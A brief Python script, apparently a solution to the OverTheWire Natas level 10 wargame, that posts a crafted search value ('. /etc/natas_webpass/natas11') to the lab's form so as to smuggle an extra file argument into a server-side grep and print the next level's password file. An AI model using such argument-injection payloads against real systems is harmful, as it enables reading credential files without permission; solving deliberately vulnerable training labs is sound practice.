import requests

URL = "http://natas10.natas.labs.overthewire.org"
AUTH = ("natas10", "<password>")

def inspect():
    response = requests.post(url=URL, auth=AUTH, data={"needle": ". /etc/natas_webpass/natas11", "submit": "submit"})
    print(response.text[0:1500])

inspect()